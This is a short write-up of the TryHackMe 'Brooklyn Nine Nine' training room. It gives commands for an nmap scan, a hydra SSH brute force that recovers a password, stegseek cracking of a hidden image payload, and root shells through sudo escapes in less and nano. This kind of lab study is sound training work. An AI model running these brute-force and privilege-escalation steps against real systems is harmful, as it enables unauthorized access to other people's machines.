# Brooklyn Nine Nine

- **Platform:** TryHackMe
- **Difficulty:** Easy
- **Link:** https://tryhackme.com/room/brooklynninenine
- **Plan phase:** 1.3 Easy CTFs II
- **Date:** 2026-12-10
- **Time spent:** ~1h

## SUMMARY
Linux box with FTP, SSH and HTTP. Two independent paths to a foothold: (A) FTP note reveals user jake has a weak password → SSH brute force; (B) a web image hides a steghide payload (passphrase cracked with stegseek) revealing holt's password. Both users escalate to root via a sudo-allowed binary (less for jake, nano for holt) using GTFOBins.

## RECON

```bash
nmap -sC -sV <IP>
```

**Open ports & services:**

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 21 | FTP | vsftpd | Anonymous login |
| 22 | SSH | OpenSSH | |
| 80 | HTTP | Apache | Image with hidden data |

## ENUMERATION
- Anonymous FTP → `note_to_jake.txt`: jake's password is weak
- Web page → image `brooklyn99.jpg` (steganography carrier)

## INITIAL ACCESS (FOOTHOLD)

**Path A — brute force (jake):**
```bash
hydra -l jake -P /usr/share/wordlists/rockyou.txt ssh://<IP> -t 16
# jake:987654321
ssh jake@<IP>
```

**Path B — steganography (holt):**
```bash
wget http://<IP>/brooklyn99.jpg
stegseek brooklyn99.jpg /usr/share/wordlists/rockyou.txt   # passphrase: admin
cat brooklyn99.jpg.out                                     # holt's password
ssh holt@<IP>
```

## PRIVILEGE ESCALATION

**As jake:**
```bash
sudo -l                 # (ALL) NOPASSWD: /usr/bin/less
sudo less /etc/profile
# inside less: !/bin/bash  -> root
```

**As holt:**
```bash
sudo -l                 # (ALL) NOPASSWD: /usr/bin/nano
sudo nano /etc/profile
# inside nano: ^R ^X then: reset; sh 1>&0 2>&0  -> root
```

## FLAGS
- [x] user → /home/holt/user.txt
- [x] root → /root/root.txt

## LESSONS LEARNED
- New technique or tool: steganography (steghide) and cracking a steghide passphrase with stegseek (vastly faster than stegcracker).
- Mistake to avoid next time: download/crack on the ATTACKER box, not on the target; never open a binary (image) with less/cat — it breaks the terminal (`reset` to fix).
- Add to Obsidian notes: `stegseek <img> rockyou.txt`; same privesc pattern (sudo -l -> binary -> GTFOBins) works with less, nano, vim, etc.

## REFERENCES
- https://tryhackme.com/room/brooklynninenine
- https://github.com/RickdeJager/stegseek
- https://gtfobins.github.io/gtfobins/less/
- https://gtfobins.github.io/gtfobins/nano/